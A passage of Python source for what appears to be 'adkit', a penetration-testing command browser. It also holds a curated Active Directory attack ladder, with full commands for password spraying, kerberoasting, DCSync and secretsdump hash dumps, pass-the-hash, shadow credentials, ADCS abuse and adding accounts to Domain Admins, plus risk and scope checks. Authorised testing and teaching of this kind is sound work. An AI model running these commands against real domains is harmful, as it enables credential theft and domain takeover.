        render(row, techs_for(conn, row["id"]), limit=10 ** 6, verbose=True, resolve=True)


@closes_connections
def preview_tech(tid: int) -> None:
    conn = connect()
    row = conn.execute(
        "SELECT t.*, e.name, e.source, e.platform, e.meta AS entry_meta"
        " FROM techniques t JOIN entries e ON e.id = t.entry_id WHERE t.id = ?",
        (tid,),
    ).fetchone()
    if not row:
        return
    print(f"[{row['source']}] {row['name']}  ({row['platform']})\n")
    head = row["kind"] or "technique"
    tags = ", ".join(x for x in (row["contexts"], row["mitre"]) if x)
    print(f"{head}" + (f"  [{tags}]" if tags else "") + "\n")
    for line in resolve_command(row["command"] or "").splitlines():
        print("  " + line)
    for ctx, code in (json.loads(row["variants"] or "{}") or {}).items():
        print(f"\n  {ctx}:")
        for line in resolve_command(code).splitlines():
            print("    " + line)
    if row["notes"]:
        print("\n  # " + row["notes"])
    url = json.loads(row["entry_meta"] or "{}").get("url")
    if url:
        print("\n  " + url)


def has_value(meta, key, wanted):
    values = [str(v).lower() for v in meta.get(key, [])]
    return any(wanted in v for v in values)


def _wanted_list(value) -> list:
    if not value:
        return []
    if isinstance(value, (list, tuple)):
        return [str(v).lower() for v in value if str(v).strip()]
    return [str(value).lower()]


def matches(conn, row, args):
    meta = json.loads(row["meta"] or "{}")
    sources = _wanted_list(getattr(args, "source", None))
    if sources and row["source"].lower() not in sources:
        return False
    if getattr(args, "platform", None):
        if args.platform.lower() not in (row["platform"] or "").lower():
            return False
    for attr, key in (("have", "items"), ("service", "services"), ("attack", "attacks")):
        wanted = getattr(args, attr, None)
        if wanted and not has_value(meta, key, wanted.lower()):
            return False
    kinds = _wanted_list(getattr(args, "kind", None))
    contexts = _wanted_list(getattr(args, "context", None))
    mitre = _wanted_list(getattr(args, "mitre", None))
    if kinds or contexts or mitre:
        techs = techs_for(conn, row["id"])
        if kinds and not any(any(w in (t["kind"] or "").lower() for w in kinds)
                             for t in techs):
            return False
        if contexts and not any(any(w in (t["contexts"] or "").lower()
                                    for w in contexts) for t in techs):
            return False
        if mitre and not any(any(w in (t["mitre"] or "").lower() for w in mitre)
                             for t in techs):
            return False
    return True


def dedupe_rows(rows: list) -> list:
    """Keep one entry per name, so a tool is not repeated across sources."""
    seen = set()
    out = []
    for row in rows:
        key = (row["name"].casefold(), (row["platform"] or "").casefold())
        if key in seen:
            continue
        seen.add(key)
        out.append(row)
    return out


def query_rows(conn, args):
    """Apply search filters, exact-name matching and the requested ordering."""
    rows = [r for r in fetch(conn, getattr(args, "query", None))
            if matches(conn, r, args)]
    query = (getattr(args, "query", None) or "").strip().casefold()
    if getattr(args, "exact", False) and query:
        rows = [r for r in rows if r["name"].casefold() == query]
    wanted_tags = set(_wanted_list(getattr(args, "tag", None)))
    if wanted_tags:
        entries = load_tags()
        rows = [r for r in rows
                if wanted_tags <= {t.casefold()
                                    for t in entries.get(r["name"].casefold(), [])}]
    if getattr(args, "dedupe", False):
        rows = dedupe_rows(rows)
    order = getattr(args, "sort", "rank")
    if order == "name":
        rows.sort(key=lambda r: (r["name"].casefold(), r["source"], r["id"]))
    elif order == "source":
        rows.sort(key=lambda r: (r["source"], r["name"].casefold(), r["id"]))
    return rows


# --------------------------------------------------------------------------- rendering


def render(row, techs, limit=2, verbose=False, resolve=True):
    meta = json.loads(row["meta"] or "{}")
    head = f"[{row['source']}] {row['name']}"
    if row["platform"]:
        head += f"  ({row['platform']})"
    print(head)
    if row["description"]:
        print("  " + clip(row["description"], 400 if verbose else 150))
    extras = []
    if meta.get("items"):
        extras.append("have: " + ", ".join(meta["items"]))
    if meta.get("services"):
        extras.append("services: " + ", ".join(meta["services"]))
    if meta.get("attacks"):
        extras.append("attacks: " + ", ".join(meta["attacks"]))
    if extras:
        print("  " + " | ".join(extras))
    if meta.get("url") and verbose:
        print("  " + meta["url"])
    if meta.get("path") and verbose:
        print("  " + meta["path"])

    shown = 0
    for tech in techs:
        if not tech["command"] and not tech["notes"]:
            continue
        if shown >= limit and not verbose:
            break
        label = tech["kind"] or "technique"
        if "," not in label:
            label = label.replace("-", " ").title()
        tags = []
        if tech["contexts"]:
            tags.append(tech["contexts"])
        if tech["mitre"]:
            tags.append("MITRE " + tech["mitre"])
        print(f"  - {label}" + (f"  [{'; '.join(tags)}]" if tags else ""))
        command = tech["command"] or ""
        if resolve:
            command = resolve_command(command)
        for line in command.splitlines():
            print("      " + line)
        for ctx, code in (json.loads(tech["variants"] or "{}") or {}).items():
            if resolve:
                code = resolve_command(code)
            first, *rest = code.splitlines()
            print(f"      {ctx}: {first}")
            for line in rest:
                print("        " + line)
        if tech["notes"]:
            print("      # " + clip(tech["notes"], 300))
        shown += 1
    if not verbose and len([t for t in techs if t["command"]]) > shown:
        print(f"  \u2026 {len(techs) - shown} more technique(s) — use show <name>")
    print()


def render_ad(row, techs):
    meta = json.loads(row["meta"] or "{}")
    attrs = meta.get("attacks", [])
    print(f"{row['name']}  [{', '.join(attrs) or 'technique'}]  ({row['platform']})")
    if meta.get("items"):
        print(f"  have: {', '.join(meta['items'])}")
    if meta.get("services"):
        print(f"  services: {', '.join(meta['services'])}")
    for tech in techs:
        for line in resolve_command(tech["command"] or "").splitlines():
            print("  $ " + line)
    print()


# --------------------------------------------------------------------------- commands


def cmd_build(args):
    build_index(refresh=args.refresh, full=args.full)


@closes_connections
def cmd_search(args):
    conn = connect()
    rows = query_rows(conn, args)
    if getattr(args, "count_only", False):
        print(len(rows))
        return
    limit = args.limit
    offset = max(0, getattr(args, "offset", 0) or 0)
    page = rows[offset:offset + limit]
    if args.json:
        print(json.dumps({
            "schema_version": JSON_SCHEMA_VERSION, "count": len(rows),
            "offset": offset, "limit": limit,
            "results": [{
                "source": r["source"], "name": r["name"],
                "platform": r["platform"], "description": r["description"],
                "meta": json.loads(r["meta"] or "{}"),
                "provenance": lookup_source_provenance(conn, r["source"]),
            } for r in page],
        }, indent=2))
        return
    print(f"{len(rows)} match(es)\n")
    for row in page:
        render(row, techs_for(conn, row["id"]), limit=args.tech_limit)
    remaining = len(rows) - offset - limit
    if remaining > 0:
        print(f"\u2026 {remaining} more — raise --limit or pass --offset {offset + limit}")


@closes_connections
def cmd_show(args):
    conn = connect()
    query = args.name.strip()
    candidates = [query]
    if query.lower().endswith(".exe"):
        candidates.append(query[:-4])
    rows = []
    for cand in candidates:
        rows = conn.execute("SELECT * FROM entries WHERE name = ? COLLATE NOCASE",
                            (cand,)).fetchall()
        if not rows:
            rows = conn.execute("SELECT * FROM entries WHERE name LIKE ? COLLATE NOCASE",
                                (f"%{cand}%",)).fetchall()
        if rows:
            break
    if not rows:
        # GTFOBins aliases (for example `python3` -> `python`) are not in FTS
        wanted = query.casefold()
        rows = [row for row in conn.execute("SELECT * FROM entries")
                if wanted in {str(a).casefold()
                              for a in json.loads(row["meta"] or "{}").get("aliases", [])}]
    if not rows:
        rows = fetch(conn, query)[:5]
    if not rows:
        raise SystemExit(f"no entry matches {query!r}")

    if args.json:
        payload = []
        for row in rows:
            payload.append({
                "source": row["source"], "name": row["name"],
                "platform": row["platform"], "description": row["description"],
                "meta": json.loads(row["meta"] or "{}"),
                "techniques": [dict(t) for t in techs_for(conn, row["id"])],
            })
        print(json.dumps(payload, indent=2))
        return

    print(f"{len(rows)} entry(ies) for {query!r}\n")
    for row in rows:
        render(row, techs_for(conn, row["id"]), limit=10_000, verbose=True)


@closes_connections
def cmd_pick(args):
    """fzf entry browser -> fzf command picker -> clipboard."""
    if not fzf_binary():
        raise SystemExit("fzf not found \u2014 install it: sudo apt install fzf")
    if not sys.stdin.isatty() and not sys.stdout.isatty():
        raise SystemExit("adkit pick needs an interactive terminal")

    conn = connect()
    rows = query_rows(conn, args)
    if not rows:
        raise SystemExit("no matches")

    here = shlex.quote(str(Path(__file__).resolve()))
    py = shlex.quote(sys.executable)
    lines = []
    for row in rows:
        count = conn.execute(
            "SELECT COUNT(*) FROM techniques WHERE entry_id = ? AND command != ''",
            (row["id"],),
        ).fetchone()[0]
        lines.append("\t".join([
            str(row["id"]), row["source"], row["name"], row["platform"] or "-",
            f"{count} cmd" + ("s" if count != 1 else ""),
            clip(row["description"], 110),
        ]))

    picked = run_fzf([
        "--delimiter=\t",
        "--with-nth=2..",
        f"--header={len(rows)} entries  \u2502  enter: choose command  \u2502  esc: quit",
        "--header-first",
        f"--preview={py} {here} _preview {{1}}",
        "--preview-window=right:60%:wrap",
        "--height=90%",
        "--reverse",
    ], lines)
    if not picked:
        return
    eid = int(picked.split("\t", 1)[0])

    techs = [t for t in techs_for(conn, eid) if t["command"]]
    if not techs:
        raise SystemExit("that entry has no documented command")

    chosen = techs[0]
    if len(techs) > 1:
        tlines = [
            "\t".join([
                str(t["id"]),
                t["kind"] or "technique",
                clip(resolve_command(t["command"]).splitlines()[0]
                     if t["command"] else "", 110),
            ])
            for t in techs
        ]
        picked_tech = run_fzf([
            "--delimiter=\t",
            "--with-nth=2,3",
            f"--header={len(techs)} commands  \u2502  enter: copy  \u2502  esc: back",
            "--header-first",
            f"--preview={py} {here} _preview_tech {{1}}",
            "--preview-window=right:60%:wrap",
            "--height=90%",
            "--reverse",
        ], tlines)
        if not picked_tech:
            return
        tid = int(picked_tech.split("\t", 1)[0])
        chosen = next(t for t in techs if t["id"] == tid)

    command = resolve_command(chosen["command"]).rstrip()
    if args.no_copy or not yank(command):
        if not args.no_copy:
            print("# no clipboard tool found \u2014 printing instead", file=sys.stderr)
    else:
        print(f"# copied: {chosen['kind'] or 'technique'}", file=sys.stderr)
    print(command)

    if not args.no_save:
        entry = conn.execute("SELECT name, source FROM entries WHERE id = ?",
                             (eid,)).fetchone()
        append_pick(Path(args.runbook) if args.runbook
                    else RUNBOOK,
                    entry["name"], entry["source"], chosen["kind"] or "technique",
                    command)


# curated credential ladder: what a credential type lets you reach next.
# each transition names the WADComs recipes that actually perform it, in
# preferred order, plus a fallback command for gaps WADComs does not cover.
NEXT_STEPS = {
    "no_creds": [
        ("Username", "Null/guest SMB and LDAP enumeration, Kerberos user enumeration",
         ["NetExec-Enum-SMB-Null", "enum4linux-ng", "Kerbrute-UserEnum"],
         "netexec smb DC -u '' -p '' --users"),
        ("Password", "AS-REP roast accounts that lack pre-auth, then crack offline",
         ["Rubeus-ASREPRoast", "Impacket-GetNPUsers", "NetExec-LDAP-ASREPRoasting"],
         "python3 GetNPUsers.py DOMAIN/ -dc-ip DC -usersfile users.txt -format hashcat"),
    ],
    "username": [
        ("Password", "Password spraying against the accounts you found",
         ["NetExec-SMB-Password-Spray", "Kerbrute-PasswordSpray"],
         "netexec smb DC -u users.txt -p 'Spring2026!' --continue-on-success"),
        ("Password", "AS-REP roast a targeted user list",
         ["Impacket-GetNPUsers", "Rubeus-ASREPRoast"],
         "python3 GetNPUsers.py DOMAIN/ -dc-ip DC -usersfile users.txt -format hashcat"),
        ("Service_Account", "Find kerberoastable service accounts from a username list",
         [],
         "python3 GetUserSPNs.py DOMAIN/user:password123 -dc-ip DC"),
    ],
    "password": [
        ("TGT", "Request a TGT and use the ccache instead of the password",
         ["Impacket-getTGT", "Rubeus-AskTGT"],
         "python3 getTGT.py DOMAIN/user:'PASS' -dc-ip DC"),
        ("TGS", "Kerberoast with the credential, then crack the service ticket offline",
         [],
         "python3 GetUserSPNs.py DOMAIN/user:'PASS' -dc-ip DC -request"),
        ("Hash", "DCSync or secretsdump to pull the NTLM hashes",
         ["Impacket-SecretsDump", "Impacket-SecretsDump-NTDS"],
         "python3 secretsdump.py DOMAIN/user:'PASS'@DC -just-dc"),
        ("Hash", "Shadow credentials: plant a Key Credential on a writable account "
                   "and recover its NT hash",
         [],
         "certipy shadow auto -u DOMAIN/user -p 'PASS' -dc-ip DC -account TARGET"),
        ("PFX", "ADCS: request a certificate from a vulnerable template (ESC1/ESC4)",
         [],
         "certipy req -u DOMAIN/user -p 'PASS' -dc-ip DC -target CA_IP "
         "-ca CA_NAME -template TEMPLATE"),
        ("Shell", "Remote execution with the plaintext credential",
         ["Impacket-PsExec", "Impacket-WMIExec", "Evil-WinRM"],
         "python3 psexec.py DOMAIN/user:'PASS'@HOST"),
        ("ACL", "Enumerate ACLs for a controlled object or writable path",
         [],
         "bloodhound-python -u user -p 'PASS' -d DOMAIN -ns DC -c All"),
        ("Delegation", "Find constrained/unconstrained delegation abuse paths",
         [],
         "python3 findDelegation.py DOMAIN/user:'PASS' -dc-ip DC"),
        ("ADCS", "Enumerate vulnerable ADCS templates",
         [],
         "certipy find -u DOMAIN/user -p 'PASS' -dc-ip DC -vulnerable"),
    ],
    "hash": [
        ("TGT", "Overpass-the-hash: turn the NT hash into a Kerberos TGT",
         ["Impacket-getTGT", "Rubeus-AskTGT"],
         "python3 getTGT.py DOMAIN/user -hashes :NTHASH -dc-ip DC"),
        ("TGS", "Kerberoast with the hash, then crack the service ticket offline",
         ["Rubeus-Kerberoast", "Impacket-GetUserSPNs", "NetExec-LDAP-Kerberoasting"],
         "python3 GetUserSPNs.py DOMAIN/user -hashes :NTHASH -dc-ip DC -request"),
        ("Hash", "DCSync to dump every account hash in the domain",
         ["Impacket-SecretsDump", "Impacket-SecretsDump-NTDS"],
         "python3 secretsdump.py DOMAIN/user@DC -hashes :NTHASH -just-dc"),
        ("Hash", "Shadow credentials: plant a Key Credential on a writable account "
                   "and recover its NT hash",
         [],
         "certipy shadow auto -u DOMAIN/user -hashes :NTHASH -dc-ip DC -account TARGET"),
        ("PFX", "ADCS: request a certificate with the NT hash (ESC1/ESC4/ESC8)",
         [],
         "certipy req -u DOMAIN/user -hashes :NTHASH -dc-ip DC -target CA_IP "
         "-ca CA_NAME -template TEMPLATE"),
        ("Shell", "Pass-the-hash remote execution",
         ["Impacket-PsExec", "Evil-WinRM-PTH", "Impacket-WMIExec"],
         "python3 psexec.py DOMAIN/user@HOST -hashes :NTHASH"),
        ("Shell", "RBCD: delegate a controlled computer account to the target host",
         [],
         "python3 rbcd.py -delegate-from 'CONTROLLED$' -delegate-to 'MACHINE$' "
         "-dc-ip DC -action write DOMAIN/user:'PASS'"),
        ("Domain_Admin", "DCSync every domain hash and call it domain admin",
         [],
         "python3 secretsdump.py DOMAIN/user@DC -hashes :NTHASH -just-dc"),
        ("ACL", "Enumerate writable ACLs and inherited rights",
         [],
         "bloodhound-python -u user -hashes :NTHASH -d DOMAIN -ns DC -c All"),
        ("Delegation", "Enumerate delegation flags on users and computers",
         [],
         "python3 findDelegation.py DOMAIN/user -hashes :NTHASH -dc-ip DC"),
        ("ADCS", "Find vulnerable certificate templates and the CA",
         [],
         "certipy find -u DOMAIN/user -hashes :NTHASH -dc-ip DC -vulnerable"),
        ("Trust", "Dump the inter-domain trust key",
         [],
         "python3 secretsdump.py -just-dc-user 'DOMAIN$' DOMAIN/user@DC -hashes :NTHASH"),
    ],
    "tgt": [
        ("TGS", "Request service tickets and kerberoast",
         ["Rubeus-Kerberoast", "Impacket-GetUserSPNs"],
         "KRB5CCNAME=tgt.ccache python3 GetUserSPNs.py DOMAIN/user -k -no-pass -request"),
        ("Hash", "secretsdump using the ccache",
         ["Impacket-SecretsDump"],
         "KRB5CCNAME=tgt.ccache python3 secretsdump.py -k -no-pass DC -just-dc"),
        ("PFX", "ADCS: request a certificate using the ccache",
         [],
         "KRB5CCNAME=tgt.ccache certipy req -u user@DOMAIN -k -no-pass -dc-ip DC "
         "-target CA_IP -ca CA_NAME -template TEMPLATE"),
        ("Shell", "Pass-the-ticket remote execution",
         ["Impacket-PsExec-PassTheTicket"],
         "KRB5CCNAME=tgt.ccache python3 psexec.py -k -no-pass HOST"),
        ("ACL", "Enumerate ACLs with the ticket cache",
         [],
         "KRB5CCNAME=tgt.ccache bloodhound-python -u user -k -no-pass -d DOMAIN -ns DC -c All"),
        ("Delegation", "Enumerate delegation with the ticket cache",
         [],
         "KRB5CCNAME=tgt.ccache python3 findDelegation.py DOMAIN/user -k -no-pass -dc-ip DC"),
        ("ADCS", "Find vulnerable templates with the ticket cache",
         [],
         "KRB5CCNAME=tgt.ccache certipy find -u user@DOMAIN -k -no-pass -dc-ip DC -vulnerable"),
    ],
    "tgs": [
        ("Password", "Crack the service ticket offline, then re-authenticate",
         [],
         "hashcat -m 13100 tgs.hash wordlist.txt"),
        ("Shell", "Use the service ticket against its service",
         ["Impacket-PsExec-PassTheTicket"],
         "KRB5CCNAME=svc.ccache python3 psexec.py -k -no-pass HOST"),
    ],
    "shell": [
        ("Hash", "Dump LSASS or run secretsdump on the host",
         ["lsassy-credsdump", "SharpDump", "SafetyKatz"],
         "Rubeus.exe dump /nowrap  or  python3 secretsdump.py -sam SAM -system SYSTEM LOCAL"),
        ("TGT", "Harvest Kerberos tickets from memory",
         ["SafetyKatz", "CredDumpWithoutMimilkatz"],
         "Rubeus.exe dump /nowrap"),
        ("Password", "Credential hunting: files, registry, GPP",
         ["Snaffler", "Seatbelt", "SharpUp", "winPEAS"],
         "Seatbelt.exe -group=all"),
        ("Local_Admin", "Escalate to local administrator (SeImpersonate or sudo)",
         [],
         "PrintSpoofer.exe -i -c cmd  or  sudo -l"),
    ],
    "pfx": [
        ("TGT", "PKINIT with the certificate",
         ["PKINIT-gettgtpkinit", "Evil-Winrm-PKINIT"],
         "certipy auth -pfx user.pfx -dc-ip DC"),
        ("Hash", "PKINIT to recover the account NT hash",
         ["PKINIT-getnthash"],
         "python3 getnthash.py -key <key> DOMAIN/user"),
    ],
    "service_account": [
        ("TGS", "Kerberoast the service account's ticket",
         [],
         "python3 GetUserSPNs.py DOMAIN/user -request -dc-ip DC"),
        ("Password", "Crack the service ticket offline",
         [],
         "hashcat -m 13100 tgs.hash wordlist.txt"),
    ],
    "adcs": [
        ("PFX", "Request a certificate from the vulnerable template",
         [],
         "certipy req -u DOMAIN/user -p 'PASS' -dc-ip DC -target CA_IP "
         "-ca CA_NAME -template TEMPLATE"),
        ("Hash", "Re-enumerate the CA and template permissions",
         [],
         "certipy find -u DOMAIN/user -p 'PASS' -dc-ip DC -vulnerable"),
    ],
    "acl": [
        ("Password", "Reset the controlled account's password",
         [],
         "bloodyAD -u DOMAIN/user -p 'PASS' -d DOMAIN --host DC set password TARGET 'NewPass123!'"),
        ("Hash", "Shadow credentials on the controlled account",
         [],
         "certipy shadow auto -u DOMAIN/user -p 'PASS' -dc-ip DC -account TARGET"),
        ("Shell", "Add the controlled account to Domain Admins",
         [],
         "net rpc group addmem 'Domain Admins' TARGET -U DOMAIN/user%PASS -S DC"),
    ],
    "delegation": [
        ("TGT", "S4U2Self/S4U2Proxy to impersonate an administrator",
         [],
         "python3 getST.py -spn cifs/DC -impersonate Administrator -dc-ip DC "
         "DOMAIN/CONTROLLED$:'PASS'"),
        ("Shell", "Use the delegated ticket against the DC",
         [],
         "KRB5CCNAME=Administrator.ccache python3 psexec.py -k -no-pass DC"),
    ],
    "local_admin": [
        ("Hash", "Dump local SAM, LSA secrets and cached credentials",
         [],
         "python3 secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL"),
        ("Domain_Admin", "If this host is a DC, DCSync with local admin rights",
         [],
         "python3 secretsdump.py DOMAIN/user@DC -just-dc"),
    ],
    "trust": [
        ("Hash", "Dump the trust key and forge an inter-realm ticket",
         [],
         "python3 secretsdump.py -just-dc-user 'DOMAIN$' DOMAIN/user@DC"),
        ("Shell", "Use the trust ticket against the trusting domain",
         [],
         "KRB5CCNAME=trust.ccache python3 psexec.py -k -no-pass DC"),
    ],
    "domain_admin": [],
}

ALIASES = {"nocreds": "no_creds", "none": "no_creds", "null": "no_creds",
           "creds": "password", "ntlm": "hash", "ntlmhash": "hash",
           "tickets": "tgt", "certificate": "pfx", "cert": "pfx",
           "da": "domain_admin", "domainadmin": "domain_admin",
           "localadmin": "local_admin", "svc": "service_account",
           "kerberoast": "service_account", "delegated": "delegation"}

# command markers that show a recipe was written for the credential we hold
VARIANT_TOKENS = {
    "password": ["password123", ":'"],
    "hash": ["-hashes", "/rc4:", " -h ", "-h "],
    "tgt": ["-k ", "-no-pass", "ccache"],
    "tgs": ["-k ", "-no-pass", "ccache"],
    "pfx": ["-pfx", "pkinit"],
    "no_creds": ["-u ''", "-no-pass", "anonymous"],
}


RISK_ORDER = {"read": 0, "credential": 1, "write": 2, "privilege": 3}


def classify_risk(target: str, hint: str, commands: list) -> str:
    """Classify a ladder transition for the safe-mode gate."""
    text = " ".join([*commands, hint or ""]).lower()
    if any(tok in text for tok in (
            "shadow auto", "rbcd", "-action write", "genericall", "writedac",
            "addmember", "forcechangepassword", "setobject", "addcomputer")):
        return "write"
    if any(tok in text for tok in (
            "secretsdump", "-just-dc", "dcsync", "lsass", "rubeus.exe dump")):
        return "privilege"
    if target.lower() in ("domain_admin", "trust"):
        return "privilege"
    if target.lower() in ("local_admin", "acl", "delegation"):
        return "write"
    if target.lower() == "shell":
        return "write"
    if target.lower() in ("service_account", "adcs"):
        return "read"
    if target.lower() in ("hash", "tgt", "tgs", "password", "pfx"):
        return "credential"
    return "read"


def risk_allowed(risk: str, safe: bool = False, allow_changes: bool = False) -> bool:
    if risk in ("read", "credential"):
        return True
    if safe:
        return False
    return allow_changes


IP_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
IPV6_CANDIDATE_RE = re.compile(r"(?<![0-9A-Fa-f:])[0-9A-Fa-f:.]{2,}(?![0-9A-Fa-f:])")

COMMAND_URL_RE = re.compile(r"""(?i)\b(?:https?|ldaps?|ftp|smb)://[^\s"']+""")


def command_url_hosts(command: str):
    """Yield DNS hosts in command URLs, including bounded nested redirect parameters."""
    matches = list(COMMAND_URL_RE.finditer(command or ""))
    if len(matches) > 64:
        yield "__invalid_url_authority__"
        return
    pending = [
        (match.group(0).rstrip(".,;)"), 0)
        for match in matches
    ]
    visited = set()
    while pending:
        candidate, depth = pending.pop()
        if candidate in visited or len(candidate) > 8192:
            continue
        visited.add(candidate)
        try:
            parsed = urlparse(candidate)
            host = parsed.hostname
            _validated_port = parsed.port
            if parsed.netloc.endswith(":"):
                raise ValueError("URL authority contains an empty port delimiter")
        except ValueError:
            yield "__invalid_url_authority__"
            continue
        if host:
            try:
                ipaddress.ip_address(host)
            except ValueError:
                yield host.lower().rstrip(".")

        # A command can wrap an external destination in a redirect parameter.
        # Decode and inspect at most two nested URL layers; fail-closed scope
        # validation must not treat the approved wrapper host as the only target.
        if depth < 2 and parsed.query:
            try:
                query_pairs = parse_qsl(parsed.query, keep_blank_values=True, max_num_fields=64)
            except ValueError:
                yield "__invalid_url_authority__"
                continue
            for _key, value in query_pairs:
                nested = value.strip()
                if re.match(r"(?i)^(?:https?|ldaps?|ftp|smb)://", nested):
                    pending.append((nested, depth + 1))




def command_ip_literals(command: str):
    """Yield valid IPv4/IPv6 literals from a command without double-counting mapped IPv4."""
    ipv6_matches = []
    for match in IPV6_CANDIDATE_RE.finditer(command or ""):
        try:
            address = ipaddress.IPv6Address(match.group(0))
        except ValueError:
            continue
        ipv6_matches.append((match.start(), match.end(), str(address)))
    for _, _, address in ipv6_matches:
        yield address
    for match in IP_RE.finditer(command or ""):
        if any(start <= match.start() and end >= match.end()
               for start, end, _ in ipv6_matches):
            continue
        try:
            yield str(ipaddress.IPv4Address(match.group(0)))
        except ValueError:
            continue


def parse_scopes(value: str | None) -> list:
    return split_targets(value)


def _normalize_scope_domain(value: str) -> str | None:
    """Canonicalize DNS names for case-insensitive, IDNA-aware scope checks."""
    if not isinstance(value, str):
        return None
    candidate = value.strip().rstrip(".")
    if candidate.startswith("*."):
        candidate = candidate[2:]
    if not candidate or len(candidate) > 253 or "/" in candidate or ":" in candidate:
        return None
    try:
        ascii_name = candidate.encode("idna").decode("ascii").lower()
    except UnicodeError:
        return None
    labels = ascii_name.split(".")
    if any(not label or len(label) > 63 for label in labels):
        return None
    return ascii_name


def in_scope(value: str, scopes: list) -> bool:
    """Match IP/CIDR or canonical DNS suffixes (case- and IDNA-insensitive)."""
    if not isinstance(value, str) or not value.strip() or not scopes:
        return False
    candidate = value.strip()
    try:
        address = ipaddress.ip_address(candidate.strip("[]"))
    except ValueError:
        address = None
    if address is not None:
        for scope in scopes:
            if not isinstance(scope, str):
                continue
            try:
                if "/" in scope and address in ipaddress.ip_network(scope, strict=False):
                    return True
                if "/" not in scope and address == ipaddress.ip_address(scope):
                    return True
            except ValueError:
                continue
        return False

    normalized_value = _normalize_scope_domain(candidate)
    if normalized_value is None:
        return False
    for scope in scopes:
        normalized_scope = _normalize_scope_domain(scope)
        if normalized_scope and (
            normalized_value == normalized_scope
            or normalized_value.endswith("." + normalized_scope)
        ):
            return True
    return False


def scope_violation(domain: str | None, endpoints: list, commands: list,
                    scopes: list) -> str | None:
    """Return the first target outside the allowlist, or None."""
    if not scopes:
        return "no explicit target scope configured"
    if domain and not in_scope(domain, scopes):
        return domain
    for endpoint in endpoints:
        if endpoint is None or endpoint == "":
            continue
        if not in_scope(str(endpoint), scopes):
            return endpoint
    for cmd in commands:
        for host in command_url_hosts(cmd or ""):
            if not in_scope(host, scopes):
                return host
        for ip in command_ip_literals(cmd or ""):
            if not in_scope(ip, scopes):
                return ip
    return None


def ladder_key(have: str) -> str:
    key = have.strip().lower().replace("-", "_").replace(" ", "_")
    return ALIASES.get(key, key)


def unknown_state_message(have: str, known) -> str:
    """Explain an unknown ladder state, with a close-match suggestion."""
    import difflib
    matches = difflib.get_close_matches(ladder_key(have), sorted(known), n=1, cutoff=0.6)
    hint = f"; did you mean {matches[0]!r}?" if matches else ""
    return f"no ladder for {have!r}{hint}; known: {', '.join(sorted(known))}"


@closes_connections
def print_ladder(have: str, service: str | None = None, per_step: int = 2,
                 domain: str | None = None, dc: str | None = None,
                 host: str | None = None, quiet: bool = False,
                 safe: bool = False) -> tuple:
    validate_target(domain, dc, host)
    key = ladder_key(have)
    chain = NEXT_STEPS.get(key)
    if chain is None:
        raise SystemExit(unknown_state_message(have, NEXT_STEPS))
    # the fallback ladder templates need no index, so search it only if we have it
    conn = connect() if DB.exists() else None
    dcs = split_targets(dc)
    hosts = split_targets(host)
    out = [f"you have: {have}", f"next steps for {key}:"]
    if domain or dcs or hosts:
        out.append("target:   "
                   + "  ".join(filter(None, [f"domain={domain}" if domain else "",
                                             f"dc={','.join(dcs)}" if dcs else "",
                                             f"host={','.join(hosts)}" if hosts else ""])))
    out.append("")
    steps = []
    for target, hint, recipes, example in chain:
        risk = classify_risk(target, hint, [example])
        if safe and not risk_allowed(risk, safe=True):
            continue
        found = []
        for name in recipes:
            row = (conn.execute(
                "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ? COLLATE NOCASE",
                (name,),
            ).fetchone() if conn else None)
            if not row:
                continue
            tech = next((t for t in techs_for(conn, row["id"]) if t["command"]), None)
            if tech:
                found.append((row, tech))
        # prefer recipes written for the credential we hold, then the transport
        want = VARIANT_TOKENS.get(key, [])

        def rank(item, want=want):
            row, tech = item
            svcs = json.loads(row["meta"] or "{}").get("services", [])
            svc_rank = 0 if (not service or any(service.lower() in s.lower()
                                               for s in svcs)) else 1
            cmd = (tech["command"] or "").lower()
            var_rank = 0 if (not want or any(tok in cmd for tok in want)) else 1
            return (svc_rank, var_rank)

        found.sort(key=rank)

        # a recipe that does not use the credential we hold is misleading;
        # show the state-correct template instead and point at the recipes
        fitted = [it for it in found
                  if not want or any(tok in (it[1]["command"] or "").lower()
                                     for tok in want)]
        raw = ([t["command"].splitlines()[0] for _, t in fitted[:per_step]]
               if fitted else [example])
        # remote execution lands on a workstation: either the target is a Shell
        # (psexec/evil-winrm) or we are already on the box (lsassy/Snaffler)
        on_host = target.lower() == "shell" or key == "shell"
        endpoints = (hosts or dcs or [None]) if on_host else (dcs or [None])
        cmds = []
        for c in raw:
            resolved = resolve_command(c)
            for endpoint in endpoints:
                if on_host and hosts:
                    line = apply_target(resolved, domain,
                                        dcs[0] if dcs else None, endpoint,
                                        fixture=endpoint)
                else:
                    line = apply_target(resolved, domain, endpoint, None)
                if line not in cmds:
                    cmds.append(line)
        recs = [r["name"] for r, _ in found[:3]]
        out.append(f"  -> {target:<9} {hint}")
        for cmd in cmds:
            out.append(f"       $ {clip(cmd, 120)}")
        if not fitted and recs:
            out.append("       recipes: " + ", ".join(recs))

        if service:
            svc_hint = service
        elif found:
            svcs = json.loads(found[0][0]["meta"] or "{}").get("services", [])
            svc_hint = svcs[0] if svcs else ""
        else:
            svc_hint = ""
        more = f"adkit.py ad --have {target.lower()}"
        if svc_hint:
            more += f" --service {svc_hint}"
        out.append(f"       more: {more}")
        out.append("")
        # a recipe can raise the class above the fallback template's (DCSync)
        risk = max(risk, classify_risk(target, hint, cmds), key=RISK_ORDER.get)
        out.append(f"       risk: {risk}")
        steps.append({"target": target, "hint": hint, "commands": cmds,
                      "recipes": recs, "more": more, "risk": risk})

    text = "\n".join(out)
    if not quiet:
        print(text)
    release(conn)
    return text, steps


RUNBOOK_HEADER = ("# adkit runbook\n\nLadder steps and picked commands, "
                  "newest last.\n")


RISK_COST = {"read": 1, "credential": 2, "write": 5, "privilege": 8}


def ladder_graph(domain: str | None = None, dc: str | None = None,
                 host: str | None = None, safe: bool = False) -> dict:
    """State -> {target: step}, built from the same printer the CLI uses."""
    graph = {}
    for state in NEXT_STEPS:
        _text, steps = print_ladder(state, domain=domain, dc=dc, host=host,
                                    quiet=True, safe=safe)
        edges = {}
        for step in steps:
            # the ladder has parallel edges to Hash (DCSync and shadow creds)
            edges.setdefault(ladder_key(step["target"]), []).append(step)
        graph[state] = edges
    return graph


def find_path(graph: dict, start: str, goal: str,
              avoid: set | None = None) -> tuple[list, int] | None:
    """Dijkstra over ladder transitions, weighted by risk class."""
    avoid = avoid or set()
    if start == goal:
        return [], 0
    queue = [(0, 0, start, [])]
    best = {start: 0}
    serial = 0
    while queue:
